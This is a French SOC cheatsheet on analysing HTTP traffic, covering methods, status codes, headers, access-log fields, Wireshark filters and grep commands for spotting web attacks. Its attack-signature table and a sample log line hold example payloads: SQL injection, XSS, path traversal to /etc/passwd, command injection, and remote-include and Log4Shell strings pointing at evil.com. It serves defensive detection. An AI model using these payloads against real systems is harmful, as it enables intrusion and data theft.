# Cheatsheet — Analyse du trafic web (HTTP)

HTTP fonctionne en **requête → réponse** : le client (navigateur, script, malware) envoie une requête, le serveur renvoie une réponse avec un **code de statut**. Analyser ces échanges, dans les logs web, une capture ou un SIEM, permet de repérer les **scans**, les **attaques applicatives** et surtout de savoir si elles ont **réussi**.

> [!IMPORTANT]
> La **requête** dit ce que le client veut ; le **code de statut** dit si ça a marché. Une attaque qui reçoit des `404` a échoué ; une attaque suivie d'un `200` mérite une investigation.

```text
GET /login.php?user=admin HTTP/1.1          ← ligne de requête : méthode, URI, version
Host: www.quicklogistics.com                ← en-têtes
User-Agent: Mozilla/5.0 ...
Cookie: session=abc123
                                            ← ligne vide
(corps : vide en GET, rempli en POST)
```

---

## 1. Les méthodes HTTP

| Méthode | Action | Où sont les données | Lecture SOC |
|:--|:--|:--|:--|
| **GET** | **Récupérer** une ressource | Dans l'**URL** | Visible dans les logs : les payloads y apparaissent en clair |
| **POST** | **Envoyer** des données (login, upload) | Dans le **corps** | **Absent des logs d'accès** : il faut le PCAP ou un WAF |
| **PUT** | **Déposer** une ressource | Corps | Sur un site classique : **suspect** (upload de webshell) |
| DELETE | Supprimer une ressource | URL | Rare sur un site public : suspect |
| HEAD | Comme GET, sans corps | | Utilisé par les **scanners** |
| OPTIONS | Lister les méthodes autorisées | | Reconnaissance |
| PATCH | Modifier partiellement | Corps | APIs |
| CONNECT | Ouvrir un **tunnel** | | Tentative d'utiliser le serveur comme proxy |
| TRACE | Renvoyer la requête reçue | | Doit être désactivée (vulnérabilité XST) |

> [!NOTE]
> Un login en **GET** met le mot de passe **dans l'URL**, donc dans les logs, l'historique et le `Referer`. En **POST**, il est dans le corps, mais **pas chiffré** pour autant sans HTTPS.

---

## 2. Les codes de statut

| Famille | Sens |
|:--|:--|
| `1xx` | Information |
| `2xx` | **Succès** |
| `3xx` | **Redirection** |
| `4xx` | **Erreur du client** |
| `5xx` | **Erreur du serveur** |

| Code | Signification | Lecture SOC |
|:--|:--|:--|
| `200` OK | Succès | En réponse à une attaque : elle a **peut-être réussi** |
| `201` Created | Ressource créée | Après un `PUT` ou `POST` suspect : fichier déposé ? |
| `204` No Content | Succès sans contenu | Fréquent sur les **beacons** C2 |
| `301` / `302` | Redirection | `302` après un login = souvent **connexion réussie** |
| `304` Not Modified | En cache | Trafic normal |
| `400` Bad Request | Requête mal formée | Payload qui casse la syntaxe, fuzzing |
| `401` Unauthorized | Authentification requise ou échouée | En masse : **brute force** |
| `403` Forbidden | Accès refusé | WAF qui bloque, zone protégée |
| `404` Not Found | Ressource inexistante | En rafale depuis une IP : **énumération de répertoires** |
| `405` Method Not Allowed | Méthode refusée | Test de `PUT` / `DELETE` par un scanner |
| `429` Too Many Requests | Limitation de débit | Brute force ralenti |
| `500` Internal Server Error | Le serveur a planté | Une **injection SQL** peut en provoquer |
| `502` / `503` | Service indisponible | Éventuel **DoS** |

> [!TIP]
> Une rafale de `404`, `401` ou `403` **suivie d'un `200`** : l'attaquant a trouvé quelque chose.

---

## 3. Les en-têtes

Les en-têtes de requête sont déclarés par le client : ils sont **falsifiables**.

| En-tête | Ce qu'il indique | Lecture SOC |
|:--|:--|:--|
| `Host` | Le domaine visé | Une IP à la place d'un nom : scan automatisé |
| `User-Agent` | Le logiciel client | Falsifiable, mais révélateur : `sqlmap`, `Nikto`, `gobuster`, `curl`, `python-requests`, `Wget`, `nmap` |
| `Referer` | La page d'origine | Absent ou incohérent : requête scriptée |
| `Cookie` | La session | Vol de session, payload injecté |
| `Authorization` | Les identifiants | **`Basic` = Base64**, pas du chiffrement |
| `X-Forwarded-For` | L'IP réelle derrière un proxy | **Falsifiable** : sert à masquer une IP ou contourner une restriction |
| `Content-Type` | Le type du corps | `multipart/form-data` = **upload de fichier** |
| `Content-Length` | La taille du corps | Anormalement grande : upload ou exfiltration |

| En-tête de réponse | Intérêt |
|:--|:--|
| `Server` | Logiciel et version (`Apache/2.4.29`) : aide l'attaquant à cibler des CVE |
| `Set-Cookie` | Création de session : souvent la preuve d'une **connexion réussie** |
| `Location` | Cible d'une redirection `3xx` |

---

## 4. Lire un log d'accès (format « combined »)

```text
203.0.113.5 - - [26/Nov/2025:10:00:00 +0100] "GET /admin.php?id=1' OR 1=1-- HTTP/1.1" 200 5320 "-" "sqlmap/1.7"
```

| Élément | Valeur | Sens |
|:--|:--|:--|
| IP client | `203.0.113.5` | **IOC** |
| Horodatage | `[26/Nov/2025:10:00:00 +0100]` | |
| Requête | `GET /admin.php?id=1' OR 1=1-- HTTP/1.1` | Méthode, URI (ici une **injection SQL**), version |
| Statut | `200` | **Succès** |
| Taille | `5320` | Octets renvoyés : une taille anormale peut signaler une fuite |
| Referer | `-` | Aucun : requête directe |
| User-Agent | `sqlmap/1.7` | **Outil d'attaque** |

> [!NOTE]
> Le **corps des `POST`** n'apparaît pas dans ce log : seule l'URI est visible.

---

## 5. Les signatures d'attaques

Les payloads sont souvent **encodés en URL** (`%27` = `'`, `%2F` = `/`) : il faut les **décoder** avant de les lire (CyberChef, *URL Decode*).

| Attaque | Indices | Exemple |
|:--|:--|:--|
| **Injection SQL** | `'`, `OR 1=1`, `UNION SELECT`, `--`, `SLEEP(`, `information_schema` | `?id=1' UNION SELECT user,pass FROM users--` |
| **XSS** | `<script>`, `onerror=`, `javascript:`, `alert(` | `?q=<script>alert(1)</script>` |
| **Path traversal / LFI** | `../`, `..%2f`, `/etc/passwd`, `win.ini` | `?page=../../../../etc/passwd` |
| **RFI** | Une URL externe en paramètre | `?page=http://evil.com/shell.txt` |
| **Injection de commande** | `;`, `\|`, `&&`, `$(`, `whoami`, `id` | `?ip=127.0.0.1;whoami` |
| **Webshell** | Fichier `.php`, `.jsp`, `.aspx` inconnu + paramètre de commande | `POST /uploads/shell.php` puis `?cmd=whoami` |
| **Énumération** | Rafale de `404` sur des chemins typiques | `/admin`, `/backup`, `/.git`, `/wp-login.php` |
| **Brute force** | Nombreux `POST /login` avec `401`, même IP | Suivi d'un `302` ou `200` : **compte compromis** |
| **Log4Shell** | `${jndi:` | `User-Agent: ${jndi:ldap://evil.com/a}` |

---

## 6. La méthode

| # | Étape | Ce qu'on cherche |
|:-:|:--|:--|
| 1 | Repérer les **IP bruyantes** | Volume par IP, rafales de `404` / `401` |
| 2 | Lire le **User-Agent** | Un outil d'attaque connu |
| 3 | Lire les **URI** et les corps, **décodés** | SQLi, XSS, traversal, commandes |
| 4 | Lire le **code de statut** | L'attaque a-t-elle **réussi** (`200`, `201`, `302`) ? |
| 5 | Suivre la suite | Upload → appel du fichier → commandes → connexion sortante |
| 6 | Extraire les **IOC** | IP, User-Agent, URI, fichiers déposés |
| 7 | Enrichir | AbuseIPDB, VirusTotal |

---

## 7. Les outils

### Wireshark

| Filtre | Effet |
|:--|:--|
| `http.request` | Les requêtes |
| `http.request.method == "POST"` | Les POST (logins, uploads) |
| `http.response.code == 200` | Les réponses OK |
| `http.response.code >= 400` | Les erreurs (scan, brute force) |
| `http.user_agent contains "sqlmap"` | Un outil d'attaque |
| `http.request.uri contains "../"` | Path traversal |
| `http.host == "exemple.com"` | Un site précis |

| Fonction | Usage |
|:--|:--|
| **Follow → HTTP Stream** | Lire l'échange complet |
| **File → Export Objects → HTTP** | Récupérer les fichiers transférés |
| **Statistics → HTTP → Requests** | Vue d'ensemble des URI demandées |

### Ligne de commande

```bash
# Top des IP les plus actives
cut -d' ' -f1 access.log | sort | uniq -c | sort -rn | head

# Répartition des codes de statut
awk '{print $9}' access.log | sort | uniq -c | sort -rn

# User-Agents utilisés
awk -F'"' '{print $6}' access.log | sort | uniq -c | sort -rn

# Payloads typiques
grep -iE "union|select|<script|\.\./|etc/passwd|cmd=|whoami" access.log

# Toutes les requêtes d'une IP
grep "203.0.113.5" access.log
```

---

> [!TIP]
> **À retenir**
> - **Méthode + URI + statut + User-Agent** : quatre champs suffisent pour qualifier la plupart des attaques web.
> - Une rafale d'erreurs **suivie d'un `200` ou `302`** signale une attaque réussie.
> - Le contenu des **POST** n'est pas dans les logs d'accès : il faut le **PCAP**.
